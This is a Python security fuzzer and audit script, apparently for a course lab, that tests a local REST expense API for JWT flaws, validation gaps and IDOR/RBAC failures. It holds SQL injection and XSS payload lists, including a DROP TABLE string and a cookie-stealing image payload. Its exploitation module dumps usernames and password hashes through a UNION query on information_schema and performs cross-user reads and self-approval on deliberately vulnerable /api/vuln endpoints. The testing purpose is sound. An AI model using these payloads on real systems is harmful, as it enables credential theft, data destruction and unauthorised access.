import argparse
import sys
import uuid
import requests


def parse_args():
    parser = argparse.ArgumentParser(
        description="ITC 4247 Automated REST API Security Fuzzer & Exploiter"
    )
    parser.add_argument(
        "-w",
        "--host",
        default="127.0.0.1",
        help="Target host IP/domain (default: 127.0.0.1)",
    )
    parser.add_argument(
        "-p",
        "--port",
        type=int,
        default=8080,
        help="Target port (default: 8080)",
    )
    return parser.parse_args()


class SecurityFuzzer:
    def __init__(self, base_url: str):
        self.base_url = base_url.rstrip("/")
        self.session = requests.Session()
        self.results = []
        self.paths = {}
        self.schemas = {}
        self.expense_schema_sample = {}
        self.created_expense_id = 1

    def record(self, category: str, test_name: str, passed: bool, detail: str):
        status = "PASS" if passed else "FAIL"
        self.results.append((category, test_name, status, detail))
        print(f"[{status}] {category:<15} | {test_name:<38} | {detail}")

    def discover_openapi(self) -> bool:
        try:
            r = self.session.get(f"{self.base_url}/openapi.json", timeout=5)
            if r.status_code != 200:
                self.record("Discovery", "Fetch OpenAPI Spec", False, f"HTTP {r.status_code}")
                return False

            spec = r.json()
            self.paths = spec.get("paths", {})
            total_ops = sum(len(methods) for methods in self.paths.values())
            self.schemas = spec.get("components", {}).get("schemas", {})
            self._build_sample_expense_payload()

            self.record(
                "Discovery",
                "Enumerate OpenAPI Routes",
                total_ops >= 8,
                f"Found {total_ops} operations across {len(self.paths)} paths",
            )
            return True
        except requests.RequestException as exc:
            self.record("Discovery", "Target Reachability", False, str(exc))
            return False

    def _find_schema(self, keywords: tuple[str, ...]) -> dict:
        for name, schema in self.schemas.items():
            lower_name = name.lower()
            if (
                any(k in lower_name for k in keywords)
                and "response" not in lower_name
                and "out" not in lower_name
            ):
                return schema
        return {}

    def _build_sample_expense_payload(self):
        create_schema = self._find_schema(("expensecreate", "expensein", "expense"))
        props = create_schema.get("properties", {})

        sample = {}
        for field_name, meta in props.items():
            field_type = meta.get("type", "string")
            if "anyOf" in meta:
                types = [item.get("type") for item in meta["anyOf"] if item.get("type") != "null"]
                field_type = types[0] if types else "string"

            if field_name in ("amount", "price", "cost", "total") or field_type in ("number", "integer"):
                sample[field_name] = 45.50
            elif "date" in field_name:
                sample[field_name] = "2026-12-01"
            else:
                sample[field_name] = "Security Audit Test Item"

        if not sample:
            sample = {"title": "Security Audit Test Item", "amount": 45.50, "category": "Travel"}
        self.expense_schema_sample = sample

    def register_and_login(self, role: str = "employee") -> tuple[str, str, str]:
        suffix = uuid.uuid4().hex[:8]
        username = f"fuzz_{role}_{suffix}"
        email = f"{username}@example.com"
        password = "StrongPassword123!"

        reg_schema = self._find_schema(("usercreate", "register", "signup", "userin"))
        reg_props = reg_schema.get("properties", {})
        if reg_props:
            reg_payload = {}
            for k in reg_props:
                if "email" in k:
                    reg_payload[k] = email
                elif "pass" in k:
                    reg_payload[k] = password
                elif "role" in k:
                    reg_payload[k] = role
                else:
                    reg_payload[k] = username
        else:
            reg_payload = {
                "username": username,
                "email": email,
                "password": password,
                "role": role,
            }

        self.session.post(f"{self.base_url}/api/auth/register", json=reg_payload, timeout=5)

        login_schema = self._find_schema(("userlogin", "login", "tokenrequest"))
        login_props = login_schema.get("properties", {})
        if login_props:
            login_payload = {}
            for k in login_props:
                if "email" in k:
                    login_payload[k] = email
                elif "pass" in k:
                    login_payload[k] = password
                else:
                    login_payload[k] = username
        else:
            login_payload = {"username": username, "password": password}

        login_resp = self.session.post(
            f"{self.base_url}/api/auth/login", json=login_payload, timeout=5
        )
        if login_resp.status_code != 200:
            return username, email, ""

        token = login_resp.json().get("access_token", "")
        return username, email, token

    def test_auth_and_jwt(self, valid_token: str):
        r_no_auth = self.session.get(f"{self.base_url}/api/expenses", timeout=5)
        self.record(
            "Auth / JWT",
            "Reject Unauthenticated GET /api/expenses",
            r_no_auth.status_code in (401, 403),
            f"HTTP {r_no_auth.status_code}",
        )

        tampered = valid_token[:-4] + "dead" if len(valid_token) > 10 else "invalid.jwt.token"
        r_tamper = self.session.get(
            f"{self.base_url}/api/users/me",
            headers={"Authorization": f"Bearer {tampered}"},
            timeout=5,
        )
        self.record(
            "Auth / JWT",
            "Reject Tampered JWT Signature",
            r_tamper.status_code in (401, 403),
            f"HTTP {r_tamper.status_code}",
        )

        r_malformed = self.session.get(
            f"{self.base_url}/api/users/me",
            headers={"Authorization": "Bearer not-a-valid-jwt"},
            timeout=5,
        )
        self.record(
            "Auth / JWT",
            "Reject Malformed Bearer Token",
            r_malformed.status_code in (401, 403),
            f"HTTP {r_malformed.status_code}",
        )

    def test_sqli_and_xss(self, token: str):
        headers = {"Authorization": f"Bearer {token}"}
        sqli_payloads = [
            "' OR '1'='1' --",
            "admin' UNION SELECT 1,2,3,4,5 --",
            "1; DROP TABLE expenses; --",
        ]
        xss_payloads = [
            "<script>alert(1)</script>",
            "\"><img src=x onerror=alert(document.cookie)>",
        ]

        sqli_safe = True
        last_code = 0
        for payload in sqli_payloads:
            r = self.session.post(
                f"{self.base_url}/api/auth/login",
                json={"username": payload, "email": payload, "password": "' OR 1=1 --"},
                timeout=5,
            )
            last_code = r.status_code
            if r.status_code == 200 or r.status_code >= 500:
                sqli_safe = False
                break

        self.record(
            "SQL Injection",
            "Login Auth Bypass & 500 Crash Check",
            sqli_safe,
            f"Blocked safely (HTTP {last_code})",
        )

        text_keys = [k for k, v in self.expense_schema_sample.items() if isinstance(v, str)]
        inj_safe = True
        for payload in sqli_payloads + xss_payloads:
            fuzzed_body = dict(self.expense_schema_sample)
            for k in text_keys:
                fuzzed_body[k] = payload

            r = self.session.post(
                f"{self.base_url}/api/expenses",
                headers=headers,
                json=fuzzed_body,
                timeout=5,
            )
            if r.status_code >= 500:
                inj_safe = False
                break

        self.record(
            "Input Fuzzing",
            "SQLi/XSS Payloads in Expense Body",
            inj_safe,
            "No 500 server crashes (ORM parameterized)",
        )

    def test_boundary_and_types(self, token: str):
        headers = {"Authorization": f"Bearer {token}"}
        numeric_keys = [
            k for k, v in self.expense_schema_sample.items() if isinstance(v, (int, float))
        ]
        text_keys = [k for k, v in self.expense_schema_sample.items() if isinstance(v, str)]

        if numeric_keys:
            neg_body = dict(self.expense_schema_sample)
            neg_body[numeric_keys[0]] = -500.00
            r_neg = self.session.post(
                f"{self.base_url}/api/expenses", headers=headers, json=neg_body, timeout=5
            )
            self.record(
                "Validation",
                "Reject Negative Numeric Amount",
                r_neg.status_code == 422,
                f"HTTP {r_neg.status_code}",
            )

            type_body = dict(self.expense_schema_sample)
            type_body[numeric_keys[0]] = "not_a_number"
            r_type = self.session.post(
                f"{self.base_url}/api/expenses", headers=headers, json=type_body, timeout=5
            )
            self.record(
                "Validation",
                "Reject Type Confusion (String->Float)",
                r_type.status_code == 422,
                f"HTTP {r_type.status_code}",
            )

        if text_keys:
            long_body = dict(self.expense_schema_sample)
            long_body[text_keys[0]] = "A" * 10000
            r_long = self.session.post(
                f"{self.base_url}/api/expenses", headers=headers, json=long_body, timeout=5
            )
            self.record(
                "Validation",
                "Reject Oversized String (10,000 chars)",
                r_long.status_code == 422,
                f"HTTP {r_long.status_code}",
            )

    def test_idor_and_rbac(self, emp_a_token: str, emp_b_token: str, mgr_token: str):
        headers_a = {"Authorization": f"Bearer {emp_a_token}"}
        headers_b = {"Authorization": f"Bearer {emp_b_token}"}
        headers_mgr = {"Authorization": f"Bearer {mgr_token}"}

        create_r = self.session.post(
            f"{self.base_url}/api/expenses",
            headers=headers_a,
            json=self.expense_schema_sample,
            timeout=5,
        )
        if create_r.status_code not in (200, 201):
            self.record(
                "Setup",
                "Create Baseline Expense for IDOR Test",
                False,
                f"HTTP {create_r.status_code}: {create_r.text[:80]}",
            )
            return

        expense_id = create_r.json().get("id", 1)
        self.created_expense_id = expense_id

        r_idor_get = self.session.get(
            f"{self.base_url}/api/expenses/{expense_id}", headers=headers_b, timeout=5
        )
        self.record(
            "IDOR / RBAC",
            f"Block Cross-Employee GET /expenses/{expense_id}",
            r_idor_get.status_code in (403, 404),
            f"HTTP {r_idor_get.status_code}",
        )

        r_idor_del = self.session.delete(
            f"{self.base_url}/api/expenses/{expense_id}", headers=headers_b, timeout=5
        )
        self.record(
            "IDOR / RBAC",
            f"Block Cross-Employee DELETE /expenses/{expense_id}",
            r_idor_del.status_code in (403, 404),
            f"HTTP {r_idor_del.status_code}",
        )

        r_emp_patch = self.session.patch(
            f"{self.base_url}/api/expenses/{expense_id}/status",
            headers=headers_a,
            json={"status": "approved"},
            timeout=5,
        )
        self.record(
            "IDOR / RBAC",
            "Block Employee Status Approval (RBAC)",
            r_emp_patch.status_code == 403,
            f"HTTP {r_emp_patch.status_code}",
        )

        if mgr_token:
            r_mgr_patch = self.session.patch(
                f"{self.base_url}/api/expenses/{expense_id}/status",
                headers=headers_mgr,
                json={"status": "approved"},
                timeout=5,
            )
            if r_mgr_patch.status_code == 422:
                r_mgr_patch = self.session.patch(
                    f"{self.base_url}/api/expenses/{expense_id}/status",
                    headers=headers_mgr,
                    params={"status": "approved"},
                    timeout=5,
                )
            if r_mgr_patch.status_code == 422:
                r_mgr_patch = self.session.patch(
                    f"{self.base_url}/api/expenses/{expense_id}/status",
                    headers=headers_mgr,
                    json={"status": "APPROVED"},
                    timeout=5,
                )
            self.record(
                "IDOR / RBAC",
                "Allow Manager Status Approval (RBAC)",
                r_mgr_patch.status_code == 200,
                f"HTTP {r_mgr_patch.status_code}",
            )

    def exploit_discovered_vulns(self, emp_b_token: str):
        vuln_paths = [p for p in self.paths if "/vuln/" in p]
        if not vuln_paths:
            return

        print("\n=== Active Exploitation Module (/api/vuln/* Targets Discovered) ===\n")
        headers_b = {"Authorization": f"Bearer {emp_b_token}"}

        # 1. Exploit UNION-based SQL Injection to enumerate schema & dump users table
        if "/api/vuln/expenses/search" in self.paths:
            # Step 1a: Discover exact column names of the 'users' table via information_schema
            col_probe = (
                "' UNION SELECT '0', column_name, table_name, 'schema' "
                "FROM information_schema.columns WHERE table_name='users' -- "
            )
            pwd_col = "hashed_password"
            try:
                r_cols = self.session.get(
                    f"{self.base_url}/api/vuln/expenses/search",
                    params={"q": col_probe},
                    timeout=5,
                )
                if r_cols.status_code == 200:
                    cols = [row.get("col1", "") for row in r_cols.json()]
                    for c in cols:
                        if "pass" in c.lower():
                            pwd_col = c
                            break
            except requests.RequestException:
                pass

            # Step 1b: Dump usernames, password hashes, and roles from users table
            extracted_row = None
            sqli_union = f"' UNION SELECT CAST(id AS CHAR), username, {pwd_col}, role FROM users -- "
            try:
                r_sqli = self.session.get(
                    f"{self.base_url}/api/vuln/expenses/search",
                    params={"q": sqli_union},
                    timeout=5,
                )
                if r_sqli.status_code == 200:
                    for row in r_sqli.json():
                        if str(row.get("col2", "")).startswith("$2"):
                            extracted_row = row
                            break
            except requests.RequestException:
                pass

            if extracted_row:
                self.record(
                    "EXPLOIT [SQLi]",
                    "UNION Dump of Users & Password Hashes",
                    False,
                    f"VULNERABLE! Extracted user={extracted_row.get('col1')} ({pwd_col}={str(extracted_row.get('col2'))[:16]}...)",
                )
            else:
                self.record("EXPLOIT [SQLi]", "UNION Dump of Users Table", True, "Not exploitable")

        # 2. Exploit IDOR to read Employee A's private expense using Employee B's token
        if "/api/vuln/expenses/{expense_id}" in self.paths:
            target_id = self.created_expense_id
            try:
                r_idor = self.session.get(
                    f"{self.base_url}/api/vuln/expenses/{target_id}",
                    headers=headers_b,
                    timeout=5,
                )
                if r_idor.status_code == 200:
                    self.record(
                        "EXPLOIT [IDOR]",
                        f"Cross-User Data Theft GET /vuln/expenses/{target_id}",
                        False,
                        f"VULNERABLE! Employee B stole record: {str(r_idor.json())[:55]}...",
                    )
                else:
                    self.record("EXPLOIT [IDOR]", "Cross-User Data Theft", True, "Blocked")
            except requests.RequestException as exc:
                self.record("EXPLOIT [IDOR]", "Cross-User Data Theft", False, f"Server crash: {exc}")

        # 3. Exploit Broken RBAC to self-approve expense as a standard employee
        if "/api/vuln/expenses/{expense_id}/approve" in self.paths:
            target_id = self.created_expense_id
            try:
                r_priv = self.session.patch(
                    f"{self.base_url}/api/vuln/expenses/{target_id}/approve",
                    headers=headers_b,
                    timeout=5,
                )
                if r_priv.status_code == 200:
                    self.record(
                        "EXPLOIT [RBAC]",
                        "Privilege Escalation: Employee Self-Approval",
                        False,
                        f"VULNERABLE! Status forced to '{r_priv.json().get('status')}' by non-manager",
                    )
                else:
                    self.record("EXPLOIT [RBAC]", "Employee Self-Approval", True, "Blocked")
            except requests.RequestException as exc:
                self.record("EXPLOIT [RBAC]", "Employee Self-Approval", False, f"Server crash: {exc}")

    def run(self):
        print(f"\n=== ITC 4247 Security Fuzzer & RBAC Audit ({self.base_url}) ===\n")
        if not self.discover_openapi():
            sys.exit(1)

        _, _, token_emp_a = self.register_and_login("employee")
        _, _, token_emp_b = self.register_and_login("employee")
        _, _, token_mgr = self.register_and_login("manager")

        if not token_emp_a or not token_emp_b:
            self.record(
                "Setup",
                "Register & Authenticate Test Users",
                False,
                "Could not obtain JWT tokens from /api/auth/login",
            )
            sys.exit(1)

        self.test_auth_and_jwt(token_emp_a)
        self.test_sqli_and_xss(token_emp_a)
        self.test_boundary_and_types(token_emp_a)
        self.test_idor_and_rbac(token_emp_a, token_emp_b, token_mgr)
        self.exploit_discovered_vulns(token_emp_b)

        passed = sum(1 for r in self.results if r[2] == "PASS")
        total = len(self.results)
        print(f"\n=== Audit Complete: {passed}/{total} security checks passed ===\n")
        if passed < total:
            sys.exit(1)


if __name__ == "__main__":
    args = parse_args()
    target_url = f"http://{args.host}:{args.port}"
    SecurityFuzzer(target_url).run()